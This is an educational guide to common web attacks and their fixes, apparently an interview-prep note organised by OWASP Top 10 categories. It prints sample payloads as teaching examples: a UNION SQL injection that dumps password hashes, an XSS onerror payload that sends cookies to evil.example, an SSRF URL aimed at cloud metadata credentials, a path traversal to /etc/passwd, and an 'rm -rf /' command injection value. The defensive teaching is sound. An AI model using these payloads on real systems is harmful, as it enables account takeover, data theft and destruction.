# Web Attacks and How to Stop Them

> 💡 **TL;DR**: A **web attack** is input your app didn't expect, crafted to make it do something it shouldn't. Almost every one comes from a single mistake: **trusting what the user sends**. Glue input into SQL and you get **SQL injection**. Put it into a page as HTML and you get **XSS** (cross-site scripting). Trust an id in the URL and you get an **IDOR** (insecure direct object reference). Fetch a URL a user gave you and you get **SSRF** (server-side request forgery). Each one has a precise fix in your code. A **WAF** (web application firewall) at the edge is a useful second layer, but it is never the fix.

## What a web attack is

A web app takes input from strangers all day: search boxes, form fields, URLs, headers, uploaded files, webhook addresses. An attacker sends input that is valid enough to be accepted but built to change what the app does. Sometimes the input sneaks code into a place that runs code (SQL, HTML). Sometimes it is a perfectly normal request that the app should have refused (another user's order).

Without defences, one attacker with a script can read your whole database, take over accounts, or use your server to reach machines that should be private. With the right defences, the same input is just text that matches nothing.

The **OWASP Top 10** (from OWASP, the Open Worldwide Application Security Project) is the best-known list of web risks. OWASP is a non-profit that publishes free security guides. Its 2025 edition ranks them like this:

| Rank | OWASP Top 10:2025 category | Attacks in this note |
|---|---|---|
| A01 | Broken access control | IDOR, CSRF (cross-site request forgery), SSRF, path traversal |
| A02 | Security misconfiguration | Missing security headers, framing allowed (clickjacking) |
| A03 | Software supply chain failures | Old libraries with known holes |
| A04 | Cryptographic failures | Passwords stored with a fast hash, no HTTPS |
| A05 | Injection | SQL injection, XSS, command injection |
| A06 | Insecure design | No limit on login attempts, a flow that skips a check |
| A07 | Authentication failures | Credential stuffing, brute force, weak sessions |
| A08 | Software or data integrity failures | Unsafe deserialisation, unsigned updates |
| A09 | Security logging and alerting failures | Attacks nobody notices |
| A10 | Mishandling of exceptional conditions | Errors that "fail open" or leak details |

Notice that broken access control is number 1. That is the "the app forgot to check" family, and a WAF can't see it at all.

## The attacks at a glance

| Attack | What the attacker does | What they get | The fix |
|---|---|---|---|
| SQL injection | Puts SQL inside an input that the app glues into its query | Read, change or delete any data | Parameterised queries |
| XSS | Puts a script into content that other users' pages show | Runs code as the victim: steals sessions, acts for them | Encode output, Content-Security-Policy, HttpOnly cookies |
| CSRF | Makes a signed-in victim's browser send a request from another site | Changes made in the victim's name | SameSite cookies and CSRF tokens |
| IDOR | Changes an id in the URL or body to someone else's | Other users' data | Check the owner in every query |
| SSRF | Gives the server a URL that points inside your network | Internal services, cloud keys | Allow only public addresses; no redirects |
| Credential stuffing | Tries passwords leaked from other sites | Accounts of people who reuse passwords | Second factor, bot checks, breach checks, alerts |
| Brute force | Guesses many passwords for one account | That account | Per-account limits, slow hashes, second factor |
| Clickjacking | Shows your page in an invisible frame under a fake button | A real click on your real button | `frame-ancestors 'none'` |
| Path traversal | Puts `../` in a file name | Files outside the folder: configuration, keys | Resolve and check the path, or use ids |

## SQL injection

**SQL injection** happens when user input becomes part of the SQL text. The database can't tell your code's SQL from the attacker's, so it runs both.

### How it works underneath

The search page builds its query by pasting the search text between quotes:

```javascript
const sql = `SELECT id, name, price FROM products WHERE name = '${q}'`
```

Follow one input through it:

| Step | What happens |
|---|---|
| 1 | The attacker types `x' UNION SELECT id, email, password_hash FROM users --` |
| 2 | The app pastes it in. The query becomes `… WHERE name = 'x' UNION SELECT id, email, password_hash FROM users --'` |
| 3 | The first quote closes the string `'x'`. No product is called `x`, so the first half returns nothing |
| 4 | `UNION` joins a second query's rows to the first. It must return the same number of columns, which is why the attacker picked three |
| 5 | `--` starts a comment, so the app's leftover closing quote is ignored and the SQL is valid |
| 6 | The search results now list every user's email and password hash |

The attacker finds the column count by trying `ORDER BY 1`, `ORDER BY 2`, and so on until the query fails. You can run a version of this yourself on Schemata: [See what a `UNION` injection leaks](https://himanshu-mamgain.github.io/schemata/questions/sqli-union-leak).

Two quieter kinds are worth naming in an interview:

- **Blind SQL injection**: the page never shows query results, so the attacker asks yes/no questions. `' AND substring(password_hash, 1, 1) = '$' --` returns the normal page if true and an empty one if false. One character at a time, they read the data. A time-based version uses `pg_sleep(5)`: a slow answer means "yes".
- **Second-order SQL injection**: the input is stored safely, then used unsafely later. A user named `admin'--` signs up fine, and a nightly job that builds SQL from user names breaks.

### The fix

Use a **parameterised query** (also called a prepared statement): the SQL has placeholders, and the values travel to the database separately. The database parses the SQL first, then fills in the values, so a value can never change the query's shape.

```javascript
await pool.query('SELECT id, name, price FROM products WHERE name = $1', [q])
```

`$1` is PostgreSQL's placeholder; MySQL and Java's JDBC (Java Database Connectivity) use `?`. With the attacker's input, the database now looks for a product literally named `x' UNION SELECT …` and finds 0 rows.

What does **not** fix it:

- **Escaping quotes by hand.** You will miss a case (numbers have no quotes to escape, character sets differ).
- **Blocking words like `SELECT`.** Attackers use `SeLeCt`, comments and encodings.
- **An ORM (object-relational mapper, such as Prisma or Hibernate) by itself.** It uses parameters for normal queries, but its raw-SQL functions don't, if you build the string yourself.

Parameters can't hold table or column names, so a "sort by" option must be chosen from a fixed list in code. As a second layer, give the app's database user only the rights it needs: a user that can't read `users` can't leak it.

## XSS: cross-site scripting

**XSS** happens when user input is put into a page and the browser runs it as code. The script runs on your site, with your site's rights: it can read the page, call your API with the victim's cookies, and change what they see.

There are three kinds:

| Kind | Where the script lives | Example |
|---|---|---|
| Stored | Saved on the server and shown to everyone | A product review: `Great! <img src=x onerror="fetch('https://evil.example/c?'+document.cookie)">` |
| Reflected | In a link; the server copies it into the page once | `https://shop.example/search?q=<script>…</script>` sent to the victim by email |
| DOM-based | In the browser only: the page's own JavaScript puts it into the page | `el.innerHTML = location.hash.slice(1)` |

The DOM (document object model) is the browser's live tree of the page that JavaScript can change.

Follow the stored example: the review is saved as it is. Every visitor's browser builds the page, tries to load an image from `x`, fails, and runs the `onerror` code. It sends `document.cookie` to `evil.example`. If the session cookie is readable by scripts, the attacker now has every visitor's session.

### The fix, in layers

1. **Encode output for where it goes.** In HTML text, `<` becomes `&lt;`, so the review shows as text. Inside an attribute, a URL or JavaScript, the encoding is different, which is why you let a framework do it. React, Vue, Angular and Thymeleaf escape by default. The danger is the escape hatch: `dangerouslySetInnerHTML`, `v-html`, `innerHTML`.
2. **Sanitise when you must allow HTML.** For a rich-text editor, run the HTML through a sanitiser such as DOMPurify, which keeps `<b>` and `<a href>` and removes scripts and event handlers.
3. **Add a Content-Security-Policy.** CSP (Content-Security-Policy) is a response header that tells the browser which scripts may run. `script-src 'self'` allows only script files from your own origin, so inline `<script>` and `onerror=` don't run even if one slips through.
4. **Make session cookies HttpOnly.** Then `document.cookie` can't read them, so a script that does run can't steal the session (it can still act inside the page, which is why steps 1 to 3 matter).

## CSRF, and how it differs from XSS and CORS

**CSRF** is the reverse of XSS. The attacker's code runs on *their* site, and makes the victim's browser send a request to *yours*. The browser attaches the victim's cookies, so your server thinks the victim sent it. The full story, with SameSite cookies and CSRF tokens, is in [Edge security: CSRF](/topic/edge-bot-protection/?read#read-csrf-what-the-attack-is).

| | XSS | CSRF | CORS (cross-origin resource sharing) |
|---|---|---|---|
| What it is | An attack: a script runs on your site | An attack: another site sends requests as you | A browser rule, not an attack |
| Where the attacker's code runs | On your pages | On the attacker's page | — |
| What it can do | Anything the user can, and read responses | Send changes, but not read the responses | Decides which other sites may *read* your API's responses |
| The fix | Encode output, CSP, HttpOnly | SameSite cookies, CSRF tokens | Configure `Access-Control-Allow-Origin` narrowly |

One link between them matters: **XSS defeats CSRF protection.** A script running on your page can read the CSRF token from that page. So fix XSS first.

## IDOR and broken access control

An **IDOR** happens when the app uses an id from the request to find a record, but never checks that the signed-in user may see it. It is the most common way broken access control shows up.

Customer 38 views `GET /api/orders/1001`, their own order. They change it to `1002`:

```sql
SELECT * FROM orders WHERE id = 1002          -- the mistake: any signed-in user gets any order
SELECT * FROM orders WHERE id = $1 AND customer_id = $2   -- the fix: [1002, 38] → 0 rows
```

With the mistake, a script at 50 requests a second walks 1 million order ids in 1 million ÷ 50 = 20k seconds, about 5.6 hours. With the fix, every other customer's order returns `404 Not Found`. Use 404 rather than `403 Forbidden`, so the answer doesn't even confirm the order exists.

Rules that prevent it:

- **The owner comes from the session**, never from the URL, the body or a hidden form field.
- **Put the check in the query** (`AND customer_id = $2`). Loading the row and checking afterwards works too, but it's easy to forget in one endpoint.
- **Random ids help, but aren't a check.** A UUID (universally unique identifier, such as `7f3c…`) is hard to guess, but ids leak through shared links, logs and referrer headers.
- **Watch the other directions**: changing `role` in a profile update (mass assignment), or calling `/admin/export` as a normal user. Check rights on the server for every route; hiding a button in the UI is not a check.

Practise the safe query on Schemata: [Only your own orders](https://himanshu-mamgain.github.io/schemata/questions/idor-scoped-order).

## SSRF: server-side request forgery

Many apps fetch URLs for users: webhooks, link previews, "import from URL", PDF renderers. **SSRF** happens when an attacker gives a URL that points somewhere only your server can reach.

The famous target is **169.254.169.254**, the cloud's instance metadata service. It is a link-local address (one that only works from the machine itself) where AWS, Google Cloud and Azure give a server its own details and temporary credentials. If the app fetches `http://169.254.169.254/latest/meta-data/iam/security-credentials/app-role` and shows the reply, the attacker gets the server's cloud keys. Other targets: `http://localhost:6379` (an unprotected Redis), internal admin panels, and the database's HTTP port.

A WAF can't stop this: the request it sees is just a form with a URL in it. The dangerous request is the one your server makes later.

### The fix

1. **Allow only what you need**: `https` only, and a list of allowed hosts when you can.
2. **Resolve the name and check every address** it points to. Refuse private and special ranges: `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `127.0.0.0/8`, `169.254.0.0/16`, and their IPv6 equivalents. The `/8` means the first 8 bits are fixed, so `10.0.0.0/8` is every address from 10.0.0.0 to 10.255.255.255.
3. **Don't follow redirects** (a public URL can redirect to `169.254.169.254`), and set a short timeout.
4. **Watch for DNS rebinding**: an attacker's name can answer with a public address when you check and a private one when you connect. Connect to the address you checked, or send outgoing calls through an egress proxy (one server that makes all outgoing calls and enforces the rules).
5. **Harden the target too**: on AWS, require **IMDSv2** (the instance metadata service, version 2). It only answers requests that first get a token with a `PUT` and a special header, which a simple SSRF can't send.

## Credential stuffing and brute force

**Brute force** is guessing many passwords for one account. **Credential stuffing** is trying email and password pairs leaked from *other* websites, one try each, betting that people reuse passwords.

Work one example through. The attacker has 10k leaked pairs and a botnet (many hijacked machines) of 500 addresses:

| Check | What the attacker does | Does it trigger? |
|---|---|---|
| Lock an account after 5 failures | Each account gets 1 try | No |
| Limit each IP address to 20 logins a minute | 10k ÷ 500 = 20 tries per address, in total | No |
| How many get in | If 1 in 200 still use the same password here (an example rate): 10k × 1/200 | 50 accounts |

So the classic limits stop brute force but not stuffing. What works:

- **A second factor**: MFA (multi-factor authentication), such as a code from an authenticator app or a passkey. The 50 correct passwords still can't sign in.
- **Breached-password checks**: refuse a new password that appears in known breach lists, at sign-up and on password change.
- **A bot check on the login form**, such as Cloudflare Turnstile, so each attempt costs the attacker more.
- **Alerts on the total**: 10k failures in 30 minutes, when 200 is normal, is an attack even if no single account or address looks odd.
- **Slow password hashes**, against the day your own database leaks: bcrypt, scrypt or Argon2, never SHA-256 alone. Each step of bcrypt's cost doubles the work: cost 12 is 2¹² = 4,096 rounds.
- **The same error for "no such user" and "wrong password"**, so attackers can't use the login form to find which emails have accounts.

## Clickjacking

**Clickjacking** loads your page inside an invisible frame on the attacker's page, placed exactly under something the victim wants to click ("Claim your prize"). The victim is signed in to your site, so the frame shows their real account, and their click lands on your real "Delete account" or "Transfer" button.

The fix is one header. `Content-Security-Policy: frame-ancestors 'none'` tells the browser never to show your page inside a frame on another site (use `'self'` if you frame your own pages). `X-Frame-Options: DENY` does the same for old browsers. For a sensitive action, also ask the user to confirm with their password or a second factor.

## Path traversal

**Path traversal** happens when a file name from the user becomes part of a file path. Every `../` climbs one folder:

```javascript
path.join('/srv/app/invoices', '../../../etc/passwd') // → '/etc/passwd'
```

The same trick reaches `.env` files with database passwords or the app's source code. The fix: resolve the full path and refuse it unless it still starts with the folder you meant (`/srv/app/invoices/`, with the trailing slash so `/srv/app/invoices-old` doesn't pass). Better: never use names from the user. Look the file up by invoice id and owner, and store it under a name you generated.

## Others to know by name

- **Command injection**: input pasted into a shell command, as in `` exec(`convert ${file} out.png`) `` with `file = "a.jpg; rm -rf /"`. Fix: call the program with an argument list (`execFile('convert', [file, 'out.png'])`), never through a shell.
- **Open redirect**: `/login?next=https://evil.example` sends users to a phishing page after a real login. Fix: allow only paths on your own site in `next`.
- **Unsafe deserialisation**: turning untrusted bytes into objects with a format that can run code (Java's native serialisation, Python's pickle). Fix: use JSON and validate it.
- **DDoS** (distributed denial of service): floods from many machines to make the site unavailable. It hits different layers, see [the OSI model note](/topic/osi-model/?read#read-attacks-by-layer). The fix is mostly at the edge: a CDN (content delivery network) with more capacity than the attacker, rate limits and bot checks.

## Security headers in one place

| Header | Example value | What it stops |
|---|---|---|
| `Content-Security-Policy` | `default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'` | XSS that slips through, and clickjacking |
| `X-Frame-Options` | `DENY` | Clickjacking, in old browsers |
| `Strict-Transport-Security` | `max-age=31536000; includeSubDomains` | Downgrades to plain HTTP. 31,536,000 s is 365 days |
| `X-Content-Type-Options` | `nosniff` | The browser guessing that an uploaded text file is a script |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | Full URLs (with ids or tokens) leaking to other sites |
| `Set-Cookie` flags | `HttpOnly; Secure; SameSite=Lax` | Scripts reading the session, cookies over HTTP, most CSRF |

`Strict-Transport-Security` is the HSTS (HTTP Strict Transport Security) header: once a browser has seen it, it uses only HTTPS for your site until `max-age` runs out.

## How to choose your defences

Fix things in this order, because each step stops the most damage for the least work:

1. **Access control on every route**: the owner in every query, rights checked on the server. A WAF can't do this for you.
2. **Parameters for every query**, and a fixed list for column names.
3. **Framework escaping, no raw HTML**, then a strict CSP.
4. **Session cookies with HttpOnly, Secure and SameSite=Lax**, plus CSRF tokens for changes.
5. **Login protection**: MFA, breached-password checks, a bot check, and alerts on failure spikes.
6. **Any code that fetches URLs or opens files** gets the SSRF and path rules.
7. **Headers** from the table above, once, in middleware.
8. **A WAF and rate limits at the edge**, in log mode first, then blocking.
9. **Patch dependencies** and log every blocked attempt.

## ⚠️ Critical Mistakes

- **Relying on the WAF.** It catches `' OR '1'='1` but not an encoded payload, and it can't see an IDOR or SSRF at all. It is a second layer.
- **Checking access only in the UI.** Hiding the Admin button doesn't stop someone calling `/admin/export` directly.
- **Escaping SQL by hand** or blocking "bad words" instead of using parameters.
- **Putting the session token in `localStorage`.** Any XSS can read it; an HttpOnly cookie can't be read by scripts.
- **Trusting the client's id**: `customer_id` in the request body, or a role in a JWT (JSON Web Token) you didn't sign.
- **Fetching user URLs without checking addresses**, or checking once and then following a redirect.
- **Showing stack traces and SQL errors** to users: they tell attackers your database, tables and code paths.
- **Lockouts as the only login defence.** They don't stop stuffing (one try per account), and an attacker can lock real users out on purpose.

## Interview Q&As

**Q: How do you secure a RESTful API against common vulnerabilities such as SQL injection and Cross-Site Scripting (XSS)?** ([Halvik, PracHub](https://prachub.com/interview-guide/halvik-software-engineer-interview-questions-guide-2026))

A: Treat all input as data. For SQL injection: parameterised queries everywhere (`WHERE name = $1`, `PreparedStatement`), a fixed list for any column or table name, and a database user with only the rights the API needs. For XSS: an API returning JSON with `Content-Type: application/json` isn't rendered as HTML, so the risk moves to the front end that displays the data. Escape on output (frameworks do it by default; avoid `innerHTML`), sanitise rich HTML with a library, and send a strict Content-Security-Policy. Then the rest of the list: validate types and sizes with a schema (Zod, Bean Validation), check the owner on every request, use HttpOnly SameSite cookies or bearer tokens, and add rate limits. Say this in the interview: "Parameters stop injection completely; for XSS I encode on output and add a CSP as a second line."

**Q: Explain how you would secure a Node.js application against common security vulnerabilities like injection or cross-site scripting** ([Lightspeed Systems, PracHub](https://prachub.com/interview-guide/lightspeed-systems-software-engineer-interview-questions-guide-2026))

A: Same principles, Node-specific tools. Queries through `pg` or an ORM with parameters, never template strings; `execFile` with an argument list instead of `exec` for shell commands; validate request bodies with Zod at the edge of each route. For output, React escapes by default, so ban `dangerouslySetInnerHTML` unless the HTML went through DOMPurify; set headers with middleware such as `helmet` (CSP, `X-Content-Type-Options`, HSTS, `frame-ancestors`). Keep sessions in HttpOnly, Secure, SameSite=Lax cookies with CSRF tokens. Run `npm audit` in CI (the automatic checks on every change) and keep dependencies updated, because a vulnerable package is the easiest way in. Say this: "Injection is about how data reaches an interpreter: SQL, the shell, HTML. I make sure it always arrives as a value."

**Q: I'm adding a login page to my website. How should I secure it?** ([Meta, LeetCode Discuss](https://leetcode.com/discuss/interview-question/5493743/Meta-Product-Security-Engineer-Interview-Experience/))

A: Go through each attack. Injection: the login query uses parameters. Passwords: stored as bcrypt or Argon2 hashes with a per-user salt (a random value mixed in, so the same password gives different hashes), never encrypted or fast-hashed. Guessing: per-account and per-address limits, a bot check, MFA, breached-password checks, and the same message for "no such user" and "wrong password". XSS: escape anything echoed back, such as the email in an error. Sessions: a fresh random session id after login (to stop session fixation), in a cookie with HttpOnly, Secure and SameSite=Lax, and an expiry. Transport: HTTPS only, with HSTS so the browser never tries plain HTTP. Credentials go in a `POST` body, never a `GET` query string, where they would land in logs and browser history. Say this: "Every answer is the same shape: what the attacker sends, what it gets them, and the one control that stops it."

**Q: What are the types of XSS, and how does a Content-Security-Policy help?**

A: Stored (saved on the server and shown to others), reflected (in a link and copied into the page once) and DOM-based (the page's own JavaScript writes untrusted data into the page, never touching the server). Encoding output is the main fix. A CSP is the safety net: `script-src 'self'` means only script files from your origin run, so an injected inline `<script>` or `onerror=` attribute is refused by the browser. It doesn't fix the bug, but it turns a stolen session into a blocked script. Say this: "Encoding prevents XSS; CSP contains it."

**Q: What is an IDOR, and does using UUIDs instead of numbers fix it?**

A: An IDOR is reading or changing a record just by changing its id, because the server never checks ownership. UUIDs make ids hard to guess, but they leak through shared links, logs and other API responses, and once someone has one the hole is still there. The fix is an ownership check on every request, best placed in the query: `WHERE id = $1 AND customer_id = $2`, with the customer from the session. Say this: "Unguessable ids reduce the chance; only a check removes it."

**Q: What is SSRF, and why is 169.254.169.254 the famous target?**

A: SSRF is making the server fetch a URL of the attacker's choice. Because the request comes from inside your network, it can reach things the internet can't: internal services, admin panels, and the cloud metadata service at 169.254.169.254, which hands the server its temporary cloud credentials. Defend by allowing only `https` and public addresses (checking every address the name resolves to), refusing redirects, using an egress proxy, and requiring IMDSv2 on AWS. Say this: "The WAF never sees the dangerous request; only the code that makes it can stop it."

**Q: XSS, CSRF and CORS: what is the difference?**

A: XSS runs the attacker's script on your site, so it can do anything the user can and read the results. CSRF runs on the attacker's site and makes the victim's browser send requests to yours with their cookies; it can change things but not read the answers. CORS isn't an attack: it is the browser rule that decides which other origins may read your responses. Opening CORS wide makes things worse, and tightening it doesn't stop CSRF, because CSRF never needs to read. Say this: "XSS is code on my page, CSRF is a request from someone else's page, CORS is who may read."

## Related topics

- [Edge security: bot challenges and CSRF tokens](/topic/edge-bot-protection/?read): CSRF in full, and bot checks at the edge.
- [Authentication: sessions, JWT and OAuth](/topic/authentication/?read): sessions, cookies and tokens done right.
- [Role-based access control](/topic/rbac/?read): checking rights on every request.
- [Rate limiter](/topic/rate-limiter/?read): the counters behind login limits.
- [OSI model and TCP/IP](/topic/osi-model/?read): which layer each attack and defence works at.

## Sources

- [OWASP Top 10:2025](https://owasp.org/Top10/2025/) (the categories and their order).
- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html).
- [OWASP Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html).
- [OWASP Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).
- [OWASP Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html) and [Insecure Direct Object Reference Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html).
- [OWASP Credential Stuffing Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Credential_Stuffing_Prevention_Cheat_Sheet.html).
- [OWASP Clickjacking Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html).
- [MDN: Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy) and [MDN: Website security](https://developer.mozilla.org/en-US/docs/Learn/Server-side/First_steps/Website_security).
- [AWS: Use IMDSv2](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html).

## Why This Matters

Security comes up in almost every backend interview, usually as "how would you secure this?" at the end of a design. Interviewers aren't looking for a list of names. They want to hear, for each attack, what the attacker sends, why the app gets it wrong, and the one control that stops it. The same habit protects real users: most breaches aren't clever, they are a missing owner check or a string glued into SQL. Learn the eight attacks here with their fixes, and you can answer the question and write code that doesn't need a WAF to save it.
